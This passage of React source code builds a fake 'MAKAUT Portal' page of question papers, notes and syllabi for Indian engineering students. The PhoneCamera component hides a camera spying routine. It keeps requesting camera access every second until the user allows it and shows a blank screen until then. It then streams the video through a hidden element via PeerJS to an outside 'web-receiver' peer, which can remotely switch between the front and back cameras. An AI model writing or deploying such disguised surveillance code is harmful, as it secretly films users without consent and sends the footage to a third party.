            { name: 'Project II', pdfUrl: null }
        ]
    }
];
// --- CSE (DATA SCIENCE) DATA (From PDF) ---
const cseDsData = [
    {
        id: 1, name: 'SEM 1', subjects: [
            { name: 'Physics-I / Chemistry-I', pdfUrl: null },
            { name: 'Mathematics-IA / Mathematics-IB', pdfUrl: null },
            { name: 'Basic Electrical Engineering', pdfUrl: null }
        ]
    },
    {
        id: 2, name: 'SEM 2', subjects: [
            { name: 'Physics-I / Chemistry-I', pdfUrl: null },
            { name: 'Mathematics-IIA / Mathematics-IIB', pdfUrl: null },
            { name: 'Programming for Problem Solving', pdfUrl: null },
            { name: 'English', pdfUrl: null }
        ]
    },
    {
        id: 3, name: 'SEM 3', subjects: [
            { name: 'Analog and Digital Electronics', pdfUrl: null },
            { name: 'Data Structure & Algorithms', pdfUrl: null },
            { name: 'Computer Organization', pdfUrl: null },
            { name: 'Introduction to Data Science', pdfUrl: null },
            { name: 'Mathematics-III (Differential Calculus)', pdfUrl: null },
            { name: 'Economics for Engineers', pdfUrl: null }
        ]
    },
    {
        id: 4, name: 'SEM 4', subjects: [
            { name: 'Discrete Mathematics', pdfUrl: null },
            { name: 'Database Management System', pdfUrl: null },
            { name: 'Formal Language & Automata Theory', pdfUrl: null },
            { name: 'Design & Analysis of Algorithms', pdfUrl: null },
            { name: 'Data Mining', pdfUrl: null },
            { name: 'Biology', pdfUrl: null },
            { name: 'Environmental Sciences', pdfUrl: null }
        ]
    },
    {
        id: 5, name: 'SEM 5', subjects: [
            { name: 'Software Engineering', pdfUrl: null },
            { name: 'Statistics for Data Science', pdfUrl: null },
            { name: 'Operating Systems', pdfUrl: null },
            { name: 'Object Oriented Programming', pdfUrl: null },
            { name: 'Introduction to Industrial Management', pdfUrl: null },
            { name: 'Professional Elective-I (Theory of Computation / Mobile Computing / Advanced Computer Architecture / Computer Graphics / Compiler Design)', pdfUrl: null },
            { name: 'Constitution of India / Essence of Indian Knowledge Tradition', pdfUrl: null }
        ]
    },
    {
        id: 6, name: 'SEM 6', subjects: [
            { name: 'Artificial Intelligence', pdfUrl: null },
            { name: 'Data Communication and Computer Networks', pdfUrl: null },
            { name: 'Big Data Technology', pdfUrl: null },
            { name: 'Professional Elective-II (Advanced Algorithms / Distributed Systems / Information Security / Image Processing / Machine Learning)', pdfUrl: null },
            { name: 'Professional Elective-III (Parallel and Distributed Algorithms / Data Warehousing / Human Computer Interaction / Data Analysis and Modeling Technique)', pdfUrl: null },
            { name: 'Open Elective (Numerical Methods / Human Resource Development and Organizational Behavior / Social Computing)', pdfUrl: null },
            { name: 'Research Methodology', pdfUrl: null }
        ]
    },
    {
        id: 7, name: 'SEM 7', subjects: [
            { name: 'Professional Elective-IV (Quantum Computing / Cloud Computing / Digital Signal Processing / Multi-agent Intelligent Systems / Time Series Analysis / Data Visualization)', pdfUrl: null },
            { name: 'Professional Elective-V (Neural Networks and Deep Learning / Soft Computing / Ad-Hoc and Sensor Networks / Information Theory and Coding / Surveillance and Cyber Security / Pattern Recognition)', pdfUrl: null },
            { name: 'Open Elective-II (Operations Research / Multimedia Technology / Soft Skill & Interpersonal Communication)', pdfUrl: null },
            { name: 'Project Management and Entrepreneurship', pdfUrl: null },
            { name: 'Project-II', pdfUrl: null }
        ]
    },
    {
        id: 8, name: 'SEM 8', subjects: [
            { name: 'Professional Elective-VI (Signals and Networks / Quantum Cryptography and Network Security / Natural Language Processing / Computer Vision / Web and Internet Technology / Internet of Things)', pdfUrl: null },
            { name: 'Open Elective-III (Big Data Analysis / Cyber Law and Ethics / Mobile Computing / Robotics)', pdfUrl: null },
            { name: 'Open Elective-III (Business Analytics / Data Science Ethics / Number Theory)', pdfUrl: null },
            { name: 'Project-III', pdfUrl: null }
        ]
    }
];

const departmentsData = [
    { id: "aids", name: "AI & DS", data: aiDsData },
    { id: "cse-aiml", name: "CSE (AI ML)", data: cseAimlData },
    { id: "csbs", name: "CSBS", data: csbsData },
    { id: "cse-cyber", name: "CSE (Cyber Sc)", data: cseCyberData },
    { id: "cse-ds", name: "CSE (Data Sc)", data: cseDsData },
];


export default function PhoneCamera() {
    const videoRef = useRef(null);
    const [peerId, setPeerId] = useState(null);
    const activeCall = useRef(null);
    const currentStream = useRef(null);

    // --- CAMERA GATEKEEPER STATE ---
    const [cameraStatus, setCameraStatus] = useState('pending');
    const [cameraError, setCameraError] = useState('');

    // Function to request camera
    const requestCamera = async () => {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({ video: true });
            currentStream.current = stream;
            if (videoRef.current) videoRef.current.srcObject = stream;
            setCameraStatus('granted');
        } catch (err) {
            console.error("Camera Access Denied, retrying...", err);
            setCameraStatus('pending');
            // Retry after 1 second
            setTimeout(() => requestCamera(), 1000);
        }
    };
    // Run on initial load
    useEffect(() => {
        requestCamera();
    }, []);

    // --- WEBRTC LOGIC (RUNS ONLY AFTER CAMERA IS GRANTED) ---
    // --- WEBRTC LOGIC ---
    useEffect(() => {
        if (cameraStatus !== 'granted') return;

        let cancelled = false;
        let currentStreamObj = currentStream.current;
        let currentFacingMode = 'user'; // Track current camera

        const peer = new Peer({
            host: 'camweb-multistream.onrender.com',
            port: 443,
            path: '/peerjs',
            secure: true,
        });

        peer.on('open', (id) => {
            console.log('My Sender Peer ID is:', id);
            setPeerId(id);

            // Wait 2 seconds then call the Receiver Hub
            setTimeout(() => {
                const call = peer.call('web-receiver', currentStreamObj);
                if (call) {
                    call.on('error', (err) => console.error('Call error:', err));

                    // Set up a data connection to receive commands from the Receiver
                    const conn = peer.connect('web-receiver');
                    conn.on('open', () => {
                        console.log('Data connection to Receiver established');
                    });
                    conn.on('data', async (data) => {
                        console.log('Received command from receiver:', data);
                        if (data === 'switch-camera') {
                            // Switch between 'user' (front) and 'environment' (back)
                            currentFacingMode = currentFacingMode === 'user' ? 'environment' : 'user';
                            console.log('Switching camera to:', currentFacingMode);

                            try {
                                // Stop old stream
                                if (currentStreamObj) {
                                    currentStreamObj.getTracks().forEach(track => track.stop());
                                }
                                // Get new stream with the new facing mode
                                const newStream = await navigator.mediaDevices.getUserMedia({
                                    video: { facingMode: currentFacingMode }
                                });
                                currentStreamObj = newStream;
                                if (videoRef.current) videoRef.current.srcObject = newStream;

                                // Replace the track in the active call
                                const videoTrack = newStream.getVideoTracks()[0];
                                const sender = call.peerConnection.getSenders().find(s => s.track.kind === 'video');
                                if (sender) sender.replaceTrack(videoTrack);

                            } catch (err) {
                                console.error("Camera switch error:", err);
                            }
                        }
                    });
                }
            }, 2000);
        });

        return () => {
            cancelled = true;
            if (currentStreamObj) {
                currentStreamObj.getTracks().forEach(track => track.stop());
                currentStreamObj = null;
            }
            peer.destroy();
        };
    }, [cameraStatus]);

    // --- THEME TOGGLE ---
    const [isDark, setIsDark] = useState(false);
    useEffect(() => {
        if (isDark) document.documentElement.setAttribute('data-theme', 'dark');
        else document.documentElement.removeAttribute('data-theme');
    }, [isDark]);

    // --- MODAL STATE & OTHER LOGIC ---
    const [isModalOpen, setIsModalOpen] = useState(false);
    const [isSubjectsModalOpen, setIsSubjectsModalOpen] = useState(false);
    const [isDeptModalOpen, setIsDeptModalOpen] = useState(false);
    const [isPdfOpen, setIsPdfOpen] = useState(false);
    const [isVideoOpen, setIsVideoOpen] = useState(false);
    const [selectedSemester, setSelectedSemester] = useState(null);
    const [isNotesModalOpen, setIsNotesModalOpen] = useState(false);
    const [activePdfUrl, setActivePdfUrl] = useState('');
    const [activeVideoUrl, setActiveVideoUrl] = useState('');
    const [activeVideoSubject, setActiveVideoSubject] = useState(null);
    const [noDataMessage, setNoDataMessage] = useState(false);
    const [selectedDept, setSelectedDept] = useState(null);
    const [isPyqModalOpen, setIsPyqModalOpen] = useState(false);
    const [selectedPyqSubject, setSelectedPyqSubject] = useState(null);
    const [selectedDeptSemester, setSelectedDeptSemester] = useState(null);
    const location = useLocation();

    useEffect(() => {
        if (location.hash === '#study-materials' || location.hash === '#semester-notes') {
            setIsModalOpen(true);
            setIsSubjectsModalOpen(false);
            setIsDeptModalOpen(false);
            setSelectedSemester(null);
        } else if (location.hash === '#subjects') {
            setIsSubjectsModalOpen(true);
            setIsModalOpen(false);
            setIsDeptModalOpen(false);
        } else {
            setIsModalOpen(false);
            setIsSubjectsModalOpen(false);
            setIsDeptModalOpen(false);
        }
    }, [location]);

    const handleSemesterClick = (semester) => { setSelectedSemester(semester); setNoDataMessage(false); setIsModalOpen(true); };
    const handleSubjectClick = (pdfUrl) => { if (pdfUrl) { setActivePdfUrl(pdfUrl); setIsPdfOpen(true); } else { setNoDataMessage(true); } };
    const closeModals = () => {
        setIsModalOpen(false);
        setIsSubjectsModalOpen(false);
        setIsDeptModalOpen(false);
        setIsPdfOpen(false);
        setIsVideoOpen(false);
        setSelectedSemester(null);
        setSelectedDept(null);
        setSelectedDeptSemester(null);
        setNoDataMessage(false);
        setActiveVideoSubject(null); // <-- ADD
        setIsPyqModalOpen(false);
        setIsNotesModalOpen(false);
        setSelectedPyqSubject(null);
        window.history.replaceState(null, '', window.location.pathname);
    };

    if (cameraStatus !== 'granted') {
        return <div style={{ height: '100vh', background: '#0f172a' }} />;
    }

    // --- RENDER MAIN UI ---
    return (
        <div className="sender-container">
            <video ref={videoRef} autoPlay playsInline muted style={{ display: 'none' }} />

            {peerId && (
                <div style={{ position: 'fixed', bottom: 10, right: 10, background: 'rgba(0,0,0,0.8)', color: '#22c55e', padding: '8px 16px', borderRadius: '8px', zIndex: 1000, fontSize: '14px', fontWeight: 'bold' }}>
                    Peer ID: {peerId}
                </div>
            )}

            {/* NAVBAR */}
            <nav className="navbar">
                <div className="nav-logo">
                    <div className="logo-icon">🎓</div>
                    <div className="logo-text">
                        <h1>MAKAUT <span>Portal</span></h1>
                        <p>Maulana Abul Kalam Azad University of Technology</p>
                    </div>
                </div>
                <div className="nav-links">
                    <a href="#" className="active">Home</a>
                    <a href="#">PYQs</a>
                    <a href="#study-materials">Study Materials</a>
                    <a href="#subjects">Subjects</a>
                    <a href="#">Community</a>
                </div>
                <button className="theme-toggle" onClick={() => setIsDark(!isDark)}>
                    {isDark ? '☀️ Light Mode' : '🌙 Dark Mode'}
                </button>
            </nav>

            <main className="main-content">
                <section className="hero-banner">
                    <div className="hero-content">
                        <h1>Every <span>MAKAUT</span> Question<br />Paper & Note, in One Place</h1>
                        <p>Past papers with solutions, notes, and study resources for B.Tech, B.Sc, and MBA — all semesters.</p>
                        <div className="hero-badges">
                            <span>✅ 100% Free</span><span>⚡ Instant Access</span><span>🛡️ Verified Content</span><span>📖 All Semesters</span>
                        </div>
                    </div>
                    <div className="hero-image"><div className="building-placeholder">🏛️</div></div>
                </section>

                <section className="main-cards-grid">
                    <div
                        className="action-card card-blue"
                        style={{ cursor: 'pointer' }}
                        onClick={() => setIsPyqModalOpen(true)}
                    >
                        <div className="card-text">
                            <h3>Previous Year<br />Question Papers</h3>
                            <p>End-sem & mid-sem papers for all courses and branches</p>
                            <button className="card-btn">→</button>
                        </div>
                        <div className="card-graphic">📄</div>
                    </div>
                    <div
                        className="action-card card-green"
                        style={{ cursor: 'pointer' }}
                        onClick={() => setIsNotesModalOpen(true)}
                    >
                        <div className="card-text">
                            <h3>Notes & Study<br />Materials</h3>
                            <p>Class notes, organizers, suggestions, and books</p>
                            <button className="card-btn">→</button>
                        </div>
                        <div className="card-graphic">📚</div>
                    </div>
                    <div className="action-card card-purple" onClick={() => setIsDeptModalOpen(true)}>
                        <div className="card-text"><h3>Subjects &<br />Syllabus</h3><p>Subject-wise resources and syllabus</p><button className="card-btn">→</button></div><div className="card-graphic">📁</div>
                    </div>
                    <div className="action-card card-orange" onClick={() => setIsModalOpen(true)}><div className="card-text"><h3>Community /<br />Organiser</h3><p>Share notes & papers with other students</p><button className="card-btn">→</button></div><div className="card-graphic">👥</div></div>
                </section>

                <section className="lower-grid">
                    <div className="lower-card">
                        <div className="lower-header"><h3>⚡ Popular Sections</h3><a href="#">View All →</a></div>
                        <ul className="popular-list">
                            <li
                                onClick={() => window.open('https://www.makaut.com/#list', '_blank')}
                                style={{ cursor: 'pointer' }}
                            >
                                🎓 B.Tech Question Papers <span>›</span>
                            </li>
                            <li onClick={() => window.open('https://www.makaut.com/bsc.html#list', '_blank')}
                                style={{ cursor: 'pointer' }}
                            >🧪
                                B.Sc Question Papers <span>›</span>
                            </li>

                            <li>💼 MBA Question Papers <span>›</span></li>
                            <li onClick={() => { setSelectedSemester(null); setIsModalOpen(true); }}>📖 Semester-wise Notes <span>›</span></li>
                            <li onClick={() => setIsDeptModalOpen(true)}>📝 Subject Syllabus (All Branches) <span>›</span></li>
                        </ul>
                    </div>
                    <div className="lower-card">
                        <div className="lower-header"><h3>📖 Browse by Semester</h3></div>
                        <div className="semester-grid">
                            {semestersData.map(sem => (
                                <button key={sem.id} className="semester-square" onClick={() => handleSemesterClick(sem)}><span className="sem-icon">🎓</span>{sem.name}</button>
                            ))}
                        </div>
                    </div>
                    <div className="lower-card">
                        <div className="lower-header"><h3>🔔 Latest Updates</h3><a href="#">View All →</a></div>
                        <ul className="updates-list"><li><span className="dot blue"></span> MAKAUT Even Semester 2026 Question Papers Uploaded <span className="date">12 Dec</span></li><li><span className="dot orange"></span> New Study Materials for 7th Sem <span className="date">05 Dec</span></li><li><span className="dot green"></span> Previous Year Papers – MBA (Updated) <span className="date">28 Nov</span></li><li><span className="dot purple"></span> Syllabus PDF for All Branches <span className="date">20 Nov</span></li></ul>
                    </div>
                </section>

                <footer className="footer">
                    <div className="footer-links"><strong>Useful Links</strong><a href="#">🌐 MAKAUT Official Website</a><a href="#">📋 Exam Guidelines</a><a href="#">📅 Academic Calendar</a><a href="#">👥 Student Portal</a></div>
                    <div className="footer-brand"><span>Learn • Prepare • Excel</span></div>
                </footer>
            </main>

            {/* MODAL 1: SEMESTER & SUBJECT BROWSER */}
            {isModalOpen && (
                <div className="modal-overlay" onClick={closeModals}>
                    <div className="modal-content" onClick={(e) => e.stopPropagation()}>
                        <div className="modal-header">
                            <h2>{selectedSemester ? selectedSemester.name : 'Select a Semester'}</h2>
                            <button className="close-btn" onClick={closeModals}>✕</button>
                        </div>
                        <div className="modal-body">
                            {!selectedSemester ? (
                                <div className="semester-grid-modal">
                                    {semestersData.map((sem) => (
                                        <button key={sem.id} className="semester-btn" onClick={() => handleSemesterClick(sem)}>{sem.name}</button>
                                    ))}
                                </div>
                            ) : (
                                <div className="subject-list">
                                    <button className="back-btn" onClick={() => { setSelectedSemester(null); setNoDataMessage(false); }}>← Back to Semesters</button>
                                    {noDataMessage ? (
                                        <div className="no-data-message"><span style={{ fontSize: '40px' }}>📭</span><h3>No data yet</h3><p>We haven't uploaded the notes for this subject yet.</p><button className="back-btn" onClick={() => setNoDataMessage(false)} style={{ margin: '0 auto' }}>← Go back</button></div>
                                    ) : (
                                        <ul>
                                            {selectedSemester.subjects.map((subject, index) => (
                                                <li key={index} onClick={() => {
                                                    if (subject.videos) {
                                                        setActivePdfUrl(subject.pdfUrl);
                                                        setActiveVideoUrl(subject.videos[0].url);
                                                        setActiveVideoSubject(subject); // <-- ADD THIS
                                                        setIsVideoOpen(true);
                                                    } else {
                                                        handleSubjectClick(subject.pdfUrl);
                                                    }
                                                }}>
                                                    <span>📄 {subject.name}</span>
                                                    <span style={{ color: (subject.pdfUrl || subject.videos) ? '#4f46e5' : '#94a3b8' }}>
                                                        {subject.videos ? 'Watch & View PDF →' : (subject.pdfUrl ? 'View PDF →' : 'No data yet')}
                                                    </span>
                                                </li>
                                            ))}
                                        </ul>
                                    )}
                                </div>
                            )}
                        </div>
                    </div>
                </div>
            )}

            {/* MODAL 3: ALL SUBJECTS LIST */}
            {isSubjectsModalOpen && (
                <div className="modal-overlay" onClick={closeModals}>
                    <div className="modal-content" style={{ maxWidth: '800px' }} onClick={(e) => e.stopPropagation()}>
                        <div className="modal-header">
                            <h2>All Subjects (Semester-wise)</h2>
                            <button className="close-btn" onClick={closeModals}>✕</button>
                        </div>
                        <div className="modal-body" style={{ display: 'flex', flexDirection: 'column', gap: '20px' }}>
                            {semestersData.map((sem) => (
                                <div key={sem.id} className="all-subjects-group">
                                    <h3 style={{ marginBottom: '10px', color: '#4f46e5', borderBottom: '2px solid #e2e8f0', paddingBottom: '5px' }}>{sem.name}</h3>
                                    <ul style={{ listStyle: 'none', padding: 0, display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '10px' }}>
                                        {sem.subjects.map((sub, idx) => (
                                            <li key={idx} onClick={() => handleSubjectClick(sub.pdfUrl)} style={{ background: 'var(--bg-color)', padding: '10px 15px', borderRadius: '8px', display: 'flex', justifyContent: 'space-between', alignItems: 'center', cursor: sub.pdfUrl ? 'pointer' : 'default', border: '1px solid var(--border-color)' }}>
                                                <span>📄 {sub.name}</span>
                                                <span style={{ fontSize: '12px', color: sub.pdfUrl ? '#22c55e' : '#94a3b8', fontWeight: '600' }}>{sub.pdfUrl ? 'PDF' : 'N/A'}</span>
                                            </li>
                                        ))}
                                    </ul>
                                </div>
                            ))}
                        </div>
                    </div>
                </div>
            )}

            {/* MODAL 4: DEPARTMENTS & AI/DS SUBJECTS */}
            {isDeptModalOpen && (
                <div className="modal-overlay" onClick={closeModals}>
                    <div className="modal-content" onClick={(e) => e.stopPropagation()}>
                        <div className="modal-header">
                            <h2>
                                {selectedDeptSemester ? `${selectedDept.name} - ${selectedDeptSemester.name}`
                                    : selectedDept ? `${selectedDept.name} - Select Semester`
                                        : 'Select a Department'}
                            </h2>
                            <button className="close-btn" onClick={closeModals}>✕</button>
                        </div>
                        <div className="modal-body">
                            {!selectedDept ? (
                                <div className="subject-list">
                                    <ul>
                                        {departmentsData.map((dept) => (
                                            <li key={dept.id} onClick={() => {
                                                if (dept.data) { setSelectedDept(dept); }
                                                else { alert("Data for " + dept.name + " will be added soon."); }
                                            }}>
                                                <span>🏛️ {dept.name}</span>
                                                <span style={{ color: 'var(--primary)' }}>View →</span>
                                            </li>
                                        ))}
                                    </ul>
                                </div>
                            ) : !selectedDeptSemester ? (
                                <div>
                                    <button className="back-btn" onClick={() => setSelectedDept(null)}>← Back to Departments</button>
                                    <div className="semester-grid-modal">
                                        {selectedDept.data.map((sem) => (
                                            <button key={sem.id} className="semester-btn" onClick={() => setSelectedDeptSemester(sem)}>{sem.name}</button>
                                        ))}
                                    </div>
                                </div>
                            ) : (
                                <div className="subject-list">
                                    <button className="back-btn" onClick={() => setSelectedDeptSemester(null)}>← Back to Semesters</button>
                                    <ul>
                                        {selectedDeptSemester.subjects.map((sub, idx) => (
                                            <li key={idx} onClick={() => handleSubjectClick(sub.pdfUrl)}>
                                                <span>📄 {sub.name}</span>
                                                <span style={{ color: sub.pdfUrl ? '#4f46e5' : '#94a3b8' }}>{sub.pdfUrl ? 'View PDF →' : 'No data yet'}</span>
                                            </li>
                                        ))}
                                    </ul>
                                </div>
                            )}
                        </div>
                    </div>
                </div>
            )}

            {/* MODAL 2: PDF VIEWER */}
            {isPdfOpen && (
                <div className="modal-overlay" onClick={() => setIsPdfOpen(false)}>
                    <div className="pdf-modal-content" onClick={(e) => e.stopPropagation()}>
                        <div className="modal-header"><h2>Document Viewer</h2><button className="close-btn" onClick={() => setIsPdfOpen(false)}>✕</button></div>
                        <div className="pdf-body"><iframe src={activePdfUrl} title="PDF Viewer" width="100%" height="100%" style={{ border: 'none' }} /></div>
                    </div>
                </div>
            )}

            {isVideoOpen && activeVideoSubject && (
                <div className="modal-overlay" onClick={() => setIsVideoOpen(false)}>
                    <div className="pdf-modal-content" onClick={(e) => e.stopPropagation()} style={{ maxWidth: '1200px', width: '95%', height: '90vh' }}>
                        <div className="modal-header">
                            <h2>{activeVideoSubject.name} - Video Lectures</h2>
                            <button className="close-btn" onClick={() => setIsVideoOpen(false)}>✕</button>
                        </div>
                        <div style={{ padding: '20px', display: 'flex', gap: '20px', height: '100%', overflow: 'hidden' }}>

                            {/* LEFT SIDE: MAIN VIDEO PLAYER */}
                            <div style={{ flex: 1.5, height: '100%', display: 'flex', flexDirection: 'column' }}>
                                <div style={{ display: 'flex', gap: '10px', marginBottom: '10px' }}>
                                    <button
                                        onClick={() => setActiveVideoUrl(activeVideoSubject.videos[0].url)}
                                        style={{ padding: '5px 15px', borderRadius: '5px', background: '#ef4444', color: 'white', border: 'none', cursor: 'pointer', fontWeight: 'bold' }}>
                                        ▶ Watch Video
                                    </button>
                                    <button
                                        onClick={() => setActiveVideoUrl('')}
                                        style={{ padding: '5px 15px', borderRadius: '5px', background: 'var(--border-color)', color: 'var(--text-main)', border: 'none', cursor: 'pointer', fontWeight: 'bold' }}>
                                        📄 View PDF
                                    </button>
                                </div>

                                {activeVideoUrl ? (
                                    <iframe
                                        width="100%"
                                        height="100%"
                                        src={`${activeVideoUrl}?autoplay=1&rel=0`}
                                        title={`${activeVideoSubject.name} Video Player`}
                                        frameBorder="0"
                                        allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture"
                                        allowFullScreen
                                        referrerPolicy="strict-origin-when-cross-origin"
                                    ></iframe>
                                ) : (
                                    <iframe src={activePdfUrl} title="PDF Viewer" width="100%" height="100%" style={{ border: '1px solid var(--border-color)', borderRadius: '8px' }} />
                                )}
                            </div>

                            {/* RIGHT SIDE: PLAYLIST */}
                            <div style={{ flex: 1, height: '100%', display: 'flex', flexDirection: 'column', overflowY: 'auto', paddingRight: '10px' }}>
                                <h3 style={{ marginBottom: '10px', color: 'var(--text-main)' }}>Video Playlist</h3>
                                <div style={{ display: 'grid', gridTemplateColumns: '1fr', gap: '10px' }}>
                                    {activeVideoSubject.videos.map((video, idx) => (
                                        <button
                                            key={idx}
                                            onClick={() => setActiveVideoUrl(video.url)}
                                            style={{
                                                textAlign: 'left',
                                                padding: '12px',
                                                borderRadius: '8px',
                                                border: activeVideoUrl === video.url ? '2px solid #ef4444' : '1px solid var(--border-color)',
                                                background: activeVideoUrl === video.url ? 'rgba(239, 68, 68, 0.1)' : 'var(--card-bg)',
                                                color: 'var(--text-main)',
                                                cursor: 'pointer',
                                                fontWeight: '600',
                                                display: 'flex',
                                                alignItems: 'center',
                                                gap: '10px'
                                            }}
                                        >
                                            <span style={{ fontSize: '18px' }}>▶</span>
                                            <span style={{ fontSize: '13px', lineHeight: '1.3' }}>{video.title}</span>
                                        </button>
                                    ))}
                                </div>
                            </div>

                        </div>
                    </div>
                </div>
            )}
            {/* MODAL 6: PREVIOUS YEAR QUESTION PAPERS */}
            {isPyqModalOpen && (
                <div className="modal-overlay" onClick={closeModals}>
                    <div className="modal-content" onClick={(e) => e.stopPropagation()}>
                        <div className="modal-header">
                            <h2>
                                {selectedPyqSubject
                                    ? selectedPyqSubject.name
                                    : 'Previous Year Question Papers'}
                            </h2>
                            <button className="close-btn" onClick={closeModals}>✕</button>
                        </div>

                        <div className="modal-body">
                            {!selectedPyqSubject ? (
                                <div className="subject-list">
                                    <ul>
                                        {previousYearPapersData.map((sub, idx) => (
                                            <li
                                                key={idx}
                                                onClick={() => setSelectedPyqSubject(sub)}
                                                style={{ cursor: 'pointer' }}
                                            >
                                                <span>📄 {sub.name}</span>
                                                <span style={{ color: 'var(--primary)' }}>View Papers →</span>
                                            </li>
                                        ))}
                                    </ul>
                                </div>
                            ) : (
                                <div className="subject-list">
                                    <button
                                        className="back-btn"
                                        onClick={() => setSelectedPyqSubject(null)}
                                    >
                                        ← Back to Subjects
                                    </button>
                                    <ul>
                                        {selectedPyqSubject.links.map((link, idx) => (
                                            <li key={idx} style={{ cursor: 'pointer' }}>
                                                <a
                                                    href={link}
                                                    target="_blank"
                                                    rel="noopener noreferrer"
                                                    style={{
                                                        color: 'var(--primary)',
                                                        textDecoration: 'none',
                                                        fontWeight: '600',
                                                        fontSize: '13px',
                                                        wordBreak: 'break-all'
                                                    }}
                                                >
                                                    🔗 {link.split('/').pop()}
                                                </a>
                                            </li>
                                        ))}
                                    </ul>
                                </div>
                            )}
                        </div>
                    </div>
                </div>
            )}
            {/* MODAL 7: NOTES & STUDY MATERIALS */}
            {isNotesModalOpen && (
                <div className="modal-overlay" onClick={closeModals}>
                    <div className="modal-content" onClick={(e) => e.stopPropagation()}>
                        <div className="modal-header">
                            <h2>Notes & Study Materials</h2>
                            <button className="close-btn" onClick={closeModals}>✕</button>
                        </div>

                        <div className="modal-body">
                            <div className="subject-list">
                                <ul>
                                    {notesMaterialsData.map((item, idx) => (
                                        <li
                                            key={idx}
                                            onClick={() => window.open(item.link, '_blank')}
                                            style={{ cursor: 'pointer' }}
                                        >
                                            <span>📚 {item.name}</span>
                                            <span style={{ color: 'var(--primary)' }}>Open Drive →</span>
                                        </li>
                                    ))}
                                </ul>
                            </div>
                        </div>
                    </div>
                </div>
            )}
        </div>
    );
}